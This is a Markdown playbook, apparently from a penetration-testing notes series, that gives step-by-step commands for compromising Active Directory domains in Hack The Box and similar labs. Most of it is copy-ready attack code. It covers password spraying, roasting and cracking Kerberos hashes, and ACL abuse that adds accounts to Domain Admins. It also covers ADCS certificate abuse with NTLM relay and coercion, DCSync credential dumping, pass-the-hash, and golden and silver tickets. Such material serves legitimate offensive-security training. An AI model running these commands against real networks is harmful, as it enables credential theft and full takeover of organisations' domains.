# 07 — Active Directory Playbook

Covers HTB domain machines and multi-host AD labs: enumeration → credentials → BloodHound → Kerberos/ACL/ADCS/delegation → Domain Admin → DCSync.

Assumes:

```bash
export TARGET=<initial target IP>
export DC=<domain controller IP>
export DOMAIN=domain.htb                 # e.g. example.htb
export U=<valid_username>
export P=<valid_password>
sudo ntpdate -u $DC                     # Kerberos time sync!
```

Always sync time before Kerberos attacks. Check `/etc/hosts` has the DC hostname (e.g. `dc.$DOMAIN`) pointing to `$DC`.

---

## 1. Unauthenticated Enumeration

### Identify the DC and domain

```bash
sudo nmap -Pn -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389 -sV -sC $DC
nxc smb $DC
nxc smb $TARGET
```

`nxc smb` output reveals the domain name, hostname, OS build, and SMB signing status.

### SMB null / guest / RID brute

```bash
enum4linux-ng -A $DC | tee ad/enum4linux.txt
nxc smb $DC -u '' -p '' --shares --users --groups
nxc smb $DC -u guest -p '' --shares --users --groups --rid-brute 10000
smbclient -L //$DC/ -N
rpcclient -U "" -N $DC
```

Collect usernames into `ad/users.txt` from `enumdomusers`, `--rid-brute`, LDAP, websites, and email format guesses.

### LDAP rootDSE / anonymous

```bash
ldapsearch -x -H ldap://$DC -s base -b "" namingContexts defaultNamingContext
ldapsearch -x -H ldap://$DC -b "DC=domain,DC=htb" "(objectClass=user)" sAMAccountName
```

### Kerberos username enumeration

```bash
kerbrute userenum -d $DOMAIN --dc $DC ad/users.txt
# (install: https://github.com/ropnop/kerbrute/releases)
nmap -Pn -p88 --script krb5-enum-users --script-args krb5-enum-users.realm="$DOMAIN",userdb=ad/users.txt $DC
```

### If you have no usernames yet

- Harvest names from the company website (`cewl`, team pages), SMB shares, LDAP descriptions, `enum4linux-ng`, or default AD patterns (`first.last`, `j.doe`, `jdoe`, `firstl`).
- Generate variants:
  ```bash
  # username-anarchy: https://github.com/urbanadventurer/username-anarchy
  ./username-anarchy -i ad/names.txt > ad/users.txt
  ```
- Also test top usernames: `/usr/share/seclists/Usernames/top-usernames-shortlist.txt`.

---

## 2. Getting Valid Domain Credentials

### Password spraying

**Check lockout policy first** — spraying can lock out every account in the domain.

```bash
nxc smb $DC -u $U -p $P --pass-pol        # or with any valid creds
```

Spray one password across many users (or a few likely passwords):

```bash
kerbrute passwordspray -d $DOMAIN --dc $DC ad/users.txt 'Password123'
nxc smb $DC -u ad/users.txt -p 'Password123' --continue-on-success
nxc ldap $DC -u ad/users.txt -p 'Password123' -d $DOMAIN --continue-on-success
```

HTB boxes often have no lockout, but verify. Watch for `[+] DOMAIN\user:Password` and `Pwn3d!` (local admin on that host).

### Other sources of initial creds

- Anonymous/guest SMB shares, FTP, web app leaks, `.git`, configs, SNMP.
- AS-REPRoast → crack hash (no creds required — see below).
- GPP `cpassword` in SYSVOL (`Groups.xml`).
- Default credentials on exposed services (MSSQL `sa`, WinRM, RDP, vCenter, etc.).
- Local admin password reuse from another box.

### Verify credentials everywhere

```bash
nxc smb $DC -u $U -p $P
nxc smb $DC -u $U -p $P --shares --users --groups --local-groups
nxc smb $DC -u $U -p $P --loggedon-users --sessions --disks
nxc winrm $TARGET -u $U -p $P
nxc rdp $TARGET -u $U -p $P
nxc ldap $DC -u $U -p $P --users --groups --computers
nxc ssh $TARGET -u $U -p $P
```

Pass-the-Hash works with NTLM hashes (`-H <NTHASH>` in `nxc`/`evil-winrm`, `-hashes :<NTHASH>` in Impacket).

---

## 3. BloodHound — Do This Immediately With Any Domain Creds

```bash
# From Kali (bloodhound-python)
bloodhound-python -u $U -p $P -d $DOMAIN -ns $DC -c All --zip -o ad/bh/

# If DNS is unreliable, target the DC directly
bloodhound-python -u $U -p $P -d $DOMAIN -ns $DC --dc $DC -c All --zip -o ad/bh/
```

From a domain-joined Windows host (SharpHound):

```powershell
.\SharpHound.exe -c All --zipfilename loot.zip
```

Import the ZIP into BloodHound CE (or legacy BloodHound + Neo4j), then run the key queries:

- **Shortest Paths to Domain Admins** (from owned principals / your user)
- **Find All Domain Admins**, **Find All Domain Controllers**
- **Kerberoastable Users**, **AS-REP Roastable Users**
- **Users with DCSync / GetChanges / GetChangesAll**
- **Unconstrained Delegation** computers/users
- **Constrained Delegation** and **Resource-Based Constrained Delegation**
- **Principals with WriteDACL / GenericAll / GenericWrite / WriteOwner / ForceChangePassword** on sensitive objects
- **Sessions** / **Local Admin Rights** on computers
- **ADCS** edges (ESC1–ESC8) if BloodHound CE has ADCS collection

BloodHound turns "where do I go next?" into a shortest-path problem. Re-run after every privilege gain.

---

## 4. Kerberos Attacks

### AS-REPRoast (no pre-authentication) — no creds needed

```bash
impacket-GetNPUsers "$DOMAIN/" -usersfile ad/users.txt -format hashcat \
  -outputfile ad/asrep.txt -dc-ip $DC
# with creds (also checks all users when usersfile omitted):
impacket-GetNPUsers "$DOMAIN/$U:$P" -request -format hashcat \
  -outputfile ad/asrep.txt -dc-ip $DC

hashcat -m 18200 ad/asrep.txt /usr/share/wordlists/rockyou.txt
# AES etype 17/18: -m 19800 / 19900
```

### Kerberoasting — any domain creds

```bash
impacket-GetUserSPNs "$DOMAIN/$U:$P" -request -dc-ip $DC -outputfile ad/kerb.txt
hashcat -m 13100 ad/kerb.txt /usr/share/wordlists/rockyou.txt
# AES etype 17/18: -m 19600 / 19700
```

NXC alternative: `nxc ldap $DC -u $U -p $P --kerberoasting ad/kerb.txt`.

### Targeted Kerberoasting via ACL (GenericWrite/WriteProperty on a user)

PowerShell (PowerView):

```powershell
Set-DomainObject -Identity targetuser -Set @{serviceprincipalname='nonexistent/foo'}
Invoke-Kerberoast -Identity targetuser
```

Or `targetedKerberoast.py -v -d $DOMAIN -u $U -p $P` (tool by Shutdown, MAJ0R). Crack the resulting TGS like normal Kerberoasting.

### Password spraying via Kerberos

```bash
kerbrute passwordspray -d $DOMAIN --dc $DC ad/users.txt 'Spring2026!'
```

Kerberos spraying can be stealthier than SMB/LDAP; still check lockout policy.

---

## 5. ACL Abuse (BloodHound Edges)

Use **bloodyAD** on Kali for most ACL operations, plus PowerView when you have a Windows session.

```bash
# What can my user write?
bloodyAD --host $DC -d $DOMAIN -u $U -p $P get writable
bloodyAD --host $DC -d $DOMAIN -u $U -p $P get writable --detail
```

### ForceChangePassword / GenericAll on a user

Reset the target's password (then authenticate as them):

```bash
net rpc password "targetuser" 'NewPassw0rd!' -U "$DOMAIN/$U%$P" -S $DC
# or
bloodyAD --host $DC -d $DOMAIN -u $U -p $P set password targetuser 'NewPassw0rd!'
```

PowerView:

```powershell
Set-DomainUserPassword -Identity targetuser -AccountPassword (ConvertTo-SecureString 'NewPassw0rd!' -AsPlainText -Force)
```

### GenericAll / AddMember on a group

Add yourself (or a controlled user) to a privileged group:

```bash
bloodyAD --host $DC -d $DOMAIN -u $U -p $P add groupMember "Domain Admins" $U
net rpc group addmem "Domain Admins" $U -U "$DOMAIN/$U%$P" -S $DC
```

```powershell
Add-DomainGroupMember -Identity 'Domain Admins' -Members $U -Verbose
```

### GenericWrite on a user (besides targeted Kerberoast)

- Set a logon script path (if SYSVOL writable) → code execution when the user logs in.
- Set `altSecurityIdentities` / shadow credentials (see below).

### WriteDACL / WriteOwner (generic all-like control)

```bash
# Take ownership, then grant yourself rights
bloodyAD --host $DC -d $DOMAIN -u $U -p $P set owner targetuser $U
bloodyAD --host $DC -d $DOMAIN -u $U -p $P add genericAll targetuser $U

# Grant DCSync rights to yourself (on the domain object)
bloodyAD --host $DC -d $DOMAIN -u $U -p $P add dcsync $U
```

PowerView equivalent:

```powershell
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=htb" -PrincipalIdentity $U -Rights DCSync
```

Cleaner ACL editing tools: `impacket-dacledit` (read/modify ACLs), `impacket-owneredit`.

### GenericAll / GenericWrite on a computer → RBCD

If you control a computer object (e.g., via `SeMachineAccountPrivilege` or `MachineAccountQuota > 0` → create your own machine account):

```bash
# 1) Create an attacker-controlled computer account
impacket-addcomputer "$DOMAIN/$U:$P" -computer-name 'EVIL$' -computer-pass 'Passw0rd!' -dc-ip $DC

# 2) Configure Resource-Based Constrained Delegation on the target computer
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write -dc-ip $DC "$DOMAIN/$U:$P"
# or: bloodyAD --host $DC -d $DOMAIN -u $U -p $P add rbcd 'TARGET$' 'EVIL$'

# 3) Request a service ticket impersonating Administrator
impacket-getST -spn "cifs/target.$DOMAIN" -impersonate Administrator -dc-ip $DC "$DOMAIN/EVIL$:Passw0rd!"
export KRB5CCNAME=Administrator@cifs_target.${DOMAIN}@*.ccache   # use the generated .ccache name
# 4) Use the ticket
impacket-psexec -k -no-pass -dc-ip $DC "target.$DOMAIN"
impacket-secretsdump -k -no-pass -dc-ip $DC "target.$DOMAIN"
```

Check `MachineAccountQuota` (default 10) with PowerView (`Get-DomainObject -Identity "DC=domain,DC=htb" -Properties ms-DS-MachineAccountQuota`) or bloodyAD `get object`.

### Shadow Credentials (`msDS-KeyCredentialLink`)

With GenericWrite/GenericAll on a user or computer, add a key credential and get a TGT/hash via PKINIT:

```bash
certipy-ad shadow auto -u "$U@$DOMAIN" -p "$P" -account targetuser -dc-ip $DC
```

(Alternative: Whisker/PyWhisker + `gettgtpkinit.py` from PKINITtools.)

### GPO abuse

If you can edit a GPO that applies to a target OU/computer (BloodHound edge `GPODelegation`/GenericWrite on GPO), use `SharpGPOAbuse` or `pyGPOAbuse` to add a local admin / scheduled task on the target machines. (Editing GPOs typically requires group policy management rights; confirm the edge in BloodHound.)

### LAPS, gMSA, and GPP

```bash
# LAPS legacy passwords readable by your user
ldapsearch -x -H ldap://$DC -D "$U@$DOMAIN" -w "$P" -b "DC=domain,DC=htb" \
  "(ms-Mcs-AdmPwd=*)" sAMAccountName ms-Mcs-AdmPwd
# Windows LAPS v2
ldapsearch -x -H ldap://$DC -D "$U@$DOMAIN" -w "$P" -b "DC=domain,DC=htb" \
  "(msLAPS-Password=*)" sAMAccountName msLAPS-Password
nxc ldap $DC -u $U -p $P -M laps

# gMSA password reading
nxc ldap $DC -u $U -p $P --gmsa
gMSADumper.py -u $U -p $P -d $DOMAIN -l $DC

# Group Policy Preferences cpassword in SYSVOL
nxc smb $DC -u $U -p $P -M gpp_password
nxc smb $DC -u $U -p $P -M gpp_autologin
# Manual: find Groups.xml in SYSVOL and decrypt cpassword
gpp-decrypt '<cpassword>'
```

---

## 6. ADCS (Active Directory Certificate Services)

### Enumerate

```bash
certipy-ad find -u "$U@$DOMAIN" -p "$P" -dc-ip $DC -vulnerable -stdout
# Add -enabled to focus on enabled templates; -old for legacy
```

Read the ESC descriptions in Certipy's output carefully.

### ESC1 — Misconfigured template (enrollee supplies SAN, client auth)

```bash
certipy-ad req -u "$U@$DOMAIN" -p "$P" -ca '<CA-NAME>' \
  -template '<VULN-TEMPLATE>' -upn "administrator@$DOMAIN" -dc-ip $DC
# → administrator.pfx
certipy-ad auth -pfx administrator.pfx -domain $DOMAIN -dc-ip $DC
# → NT hash of Administrator (use for Pass-the-Hash / DCSync)
```

### ESC4 — Writable certificate template (ACL)

```bash
# Back up the template and apply a vulnerable configuration
certipy-ad template -u "$U@$DOMAIN" -p "$P" -template '<TEMPLATE>' -save-old -dc-ip $DC
# Then request as in ESC1
certipy-ad req -u "$U@$DOMAIN" -p "$P" -ca '<CA-NAME>' -template '<TEMPLATE>' \
  -upn "administrator@$DOMAIN" -dc-ip $DC
```

### ESC6 — `EDITF_ATTRIBUTESUBJECTALTNAME2` enabled on the CA

```bash
certipy-ad req -u "$U@$DOMAIN" -p "$P" -ca '<CA-NAME>' -template User \
  -upn "administrator@$DOMAIN" -dc-ip $DC
```

### ESC7 — ManageCA / ManageCertificates rights

```bash
# Grant yourself ManageCA / officer rights on the CA (requires the relevant right over the CA object)
certipy-ad ca -ca '<CA-NAME>' -add-officer "$U" -username "$U@$DOMAIN" -password "$P" -dc-ip $DC
certipy-ad ca -ca '<CA-NAME>' -enable-template 'SubCA' -username "$U@$DOMAIN" -password "$P" -dc-ip $DC
# Request with SubCA, then approve & retrieve (see Certipy docs / -h for request id flags)
```

### ESC8 — HTTP enrollment + NTLM relay (coercion)

Relay a coerced machine account (e.g., DC) to the CA's HTTP enrollment endpoint and get a certificate:

```bash
# Terminal 1 — relay to the CA web enrollment
certipy-ad relay -target 'http://ca.'$DOMAIN -template DomainController
# (or: impacket-ntlmrelayx -t http://ca.$DOMAIN/certsrv/certfnsh.asp -smb2support --adcs --template DomainController)

# Terminal 2 — coerce the DC to authenticate to you
PetitPotam.py $LHOST $DC
# or: coercer coerce -u $U -p $P -d $DOMAIN -t $DC -l $LHOST
```

Then authenticate with the issued certificate:

```bash
certipy-ad auth -pfx dc.pfx -dc-ip $DC
```

### Other ESCs (know the names)

- **ESC2** — any-purpose template / enroll with SAN from a template allowing arbitrary EKU.
- **ESC3** — Certificate Request Agent enrollment rights → request on behalf of another user.
- **ESC5** — permissive ACLs on CA-related objects (PKI objects, `Enrollment Services`).
- **ESC9 / ESC10 / ESC11 / ESC13 / ESC15** — weaker mapping / relay / issuance policy issues; `certipy-ad find -vulnerable` flags them with descriptions. Follow Certipy's output.

---

## 7. Delegation

### Unconstrained delegation

Find principals with `TRUSTED_FOR_DELEGATION` in BloodHound. If you control such a host (local admin), coerce a Domain Controller to authenticate to it and capture its TGT:

```powershell
# On the controlled host (as admin)
Rubeus.exe monitor /interval:5 /nowrap
```

```bash
# On Kali — trigger DC auth (pick one that matches the box)
PetitPotam.py $LHOST $DC
coercer coerce -u $U -p $P -d $DOMAIN -t $DC -l $LHOST
# PrinterBug: spooler-based coercion (searchsploit / impacket tools)
```

Inject the captured base64 TGT with Rubeus (`Rubeus.exe ptt /ticket:<BASE64>`) or convert it to a ccache on Kali (`impacket-ticketConverter base64.ticket dc.ccache`), then DCSync:

```bash
export KRB5CCNAME=dc.ccache
impacket-secretsdump -k -no-pass -dc-ip $DC "$DOMAIN/Administrator@$DC"
```

### Constrained delegation

If a user/computer has `msDS-AllowedToDelegateTo` pointing at a useful SPN (e.g., `cifs/DC`, `ldap/DC`, `cifs/target`) and you control that principal:

```bash
# With protocol transition (TRUSTED_TO_AUTH_FOR_DELEGATION) — impersonate any user
impacket-getST -spn "cifs/dc.$DOMAIN" -impersonate Administrator -dc-ip $DC "$DOMAIN/$U:$P"
export KRB5CCNAME=Administrator@cifs_dc.${DOMAIN}@*.ccache
impacket-psexec -k -no-pass -dc-ip $DC "dc.$DOMAIN"
```

Without protocol transition, you need the password/hash of the impersonated user; adapt with `-hashes :<NTHASH>` or provide credentials in `getST`.

### Resource-Based Constrained Delegation (RBCD)

Covered in section 5 under computer ACL abuse.

---

## 8. Domain Admin Paths: DCSync, Tickets, Pass-the-Hash

### DCSync — dump domain hashes

Requires Domain Admin / Enterprise Admin / Account Operators with replication rights, or an account you granted DCSync via WriteDACL.

```bash
# With username + password
impacket-secretsdump "$DOMAIN/$U:$P@$DC" -just-dc-ntlm
impacket-secretsdump "$DOMAIN/$U:$P@$DC" -just-dc        # includes history, kerberos keys

# With NTLM hash
impacket-secretsdump -hashes :<NTHASH> "$DOMAIN/$U@$DC" -just-dc-ntlm

# With Kerberos ccache
impacket-secretsdump -k -no-pass -dc-ip $DC "$DOMAIN/$U@$DC" -just-dc-ntlm

# Mimikatz (Windows)
# lsadump::dcsync /domain:domain.htb /user:krbtgt
# lsadump::dcsync /domain:domain.htb /user:Administrator
```

Outputs: `krbtgt` NTLM/AES keys, all user NTLM hashes, and machine account hashes.

### Use the Administrator hash

```bash
impacket-psexec "$DOMAIN/Administrator@$DC" -hashes :<NTHASH>
impacket-wmiexec "$DOMAIN/Administrator@$DC" -hashes :<NTHASH>
impacket-smbexec "$DOMAIN/Administrator@$DC" -hashes :<NTHASH>
evil-winrm -i $DC -u Administrator -H <NTHASH>
xfreerdp /v:$DC /u:Administrator /pth:<NTHASH> /cert:ignore
impacket-secretsdump "$DOMAIN/Administrator@$DC" -hashes :<NTHASH>
```

### Golden Ticket (krbtgt hash)

```bash
# Get the domain SID
impacket-lookupsid "$DOMAIN/$U:$P@$DC" | head
# or from nxc smb output: (domain:DOMAIN) (SID:S-1-5-21-...)

impacket-ticketer -nthash <KRBTGT_NTLM> -domain-sid <DOMAIN_SID> \
  -domain $DOMAIN Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass -dc-ip $DC "$DOMAIN/Administrator@$DC"
```

### Silver Ticket (service account hash / machine hash)

```bash
impacket-ticketer -nthash <SERVICE_OR_MACHINE_NTLM> -domain-sid <DOMAIN_SID> \
  -domain $DOMAIN -spn "cifs/target.$DOMAIN" Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass -dc-ip $DC "target.$DOMAIN"
```

### Pass-the-Ticket / Overpass-the-Hash

```bash
# Convert a ticket for Impacket use
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache

# Request a TGT from an NTLM hash (overpass-the-hash)
impacket-getTGT "$DOMAIN/$U" -hashes :<NTHASH> -dc-ip $DC
export KRB5CCNAME=$U.ccache
impacket-secretsdump -k -no-pass -dc-ip $DC "$DOMAIN/$U@$DC"
```

---

## 9. Unpatched DCs, Coercion & Multi-Domain Notes

### Famous DC-level bugs (check before firing)

- **Zerologon (CVE-2020-1472)** — unpatched DCs; `zerologon_tester.py <DC_NAME> $DC`; use the exploit toolkit only on old builds.
- **NoPac (CVE-2021-42278 / CVE-2021-42287)** — sAMAccountName spoofing; `noPac.py "$DOMAIN/$U:$P" -dc-ip $DC -dc-host dc.$DOMAIN -shell` (check `-h` for exact flags/`-dump`).
- **PrintNightmare (CVE-2021-34527)** — Print Spooler; remote/LPE depending on patch and config.
- **PetitPotam / PrinterBug** — coercion primitives used with relay/ADCS/unconstrained delegation, not standalone escalations.
- **SMB signing disabled + coercion** → NTLM relay (`impacket-ntlmrelayx`) to LDAP/SMB/ADCS.

Verify versions/patch levels before using any exploit; random kernel-level or DC exploits can crash the box.

### Domain trusts (multi-domain boxes)

```powershell
nltest /domain_trusts /all_trusts
Get-DomainTrust
Get-DomainTrustMapping
```

```bash
impacket-secretsdump "$DOMAIN/$U:$P@$DC" -just-dc-ntlm    # trust keys and krbtgt hashes only apply to this domain
nxc ldap $DC -u $U -p $P --trusted-for-delegation
```

Key tools: BloodHound cross-domain edges, `impacket-secretsdump` (trust account hashes), `lookupsid.py` for SID enumeration across trusts, and `raiseChild.py` (old but still referenced for child→parent escalation with krbtgt hash). Enumerate users/groups in the trusted domain with domain-qualified credentials (`TRUST/User:Pass`).

---

## 10. AD Lab Flow Summary

```
Unauth enum (nxc, enum4linux-ng, LDAP, kerbrute)
      │
      ├─ AS-REPRoast → crack → valid creds
      ├─ Password spray (check lockout) → valid creds
      └─ Guest share / web leak / GPP → valid creds
                    │
         BloodHound collection + query shortest paths
                    │
   ┌────────────────┼───────────────────┬──────────────────┐
 Kerberoast      ACL abuse            ADCS (ESC*)      Delegation
      │          (bloodyAD, RBCD,      (certipy)        (getST / Rubeus)
      │           shadow creds)             │                │
      └────────────────┴───────────────────┴────────────────┘
                    │
       Domain Admin / DCSync rights
                    │
      secretsdump → Administrator hash / krbtgt → flags
```

---

## 11. AD Checklist

- [ ] Time synced (`ntpdate -u $DC`)
- [ ] DC IP + hostnames in `/etc/hosts`
- [ ] `nxc smb`, `enum4linux-ng`, null/guest shares, RID brute
- [ ] LDAP rootDSE / anonymous bind
- [ ] Username list built (`ad/users.txt`) and validated with `kerbrute userenum`
- [ ] AS-REPRoast checked and cracked
- [ ] Password spraying done after checking lockout policy
- [ ] Any valid creds tested across SMB/LDAP/WinRM/RDP/SSH/MSSQL
- [ ] BloodHound collected and shortest paths reviewed
- [ ] Kerberoasting done
- [ ] ACL edges exploited with bloodyAD/PowerView (GenericAll, WriteDACL, WriteOwner, AddMember, ForceChangePassword, RBCD, shadow creds)
- [ ] ADCS enumerated with `certipy-ad find -vulnerable` and ESC exploited
- [ ] Delegation (unconstrained/constrained/RBCD) checked
- [ ] GPP, LAPS, gMSA checked
- [ ] DCSync performed → Administrator hash → flags on all required machines
- [ ] Golden/Silver tickets as needed for follow-on boxes
- [ ] Proof and timeline saved

Next: [08-pivoting.md](08-pivoting.md)
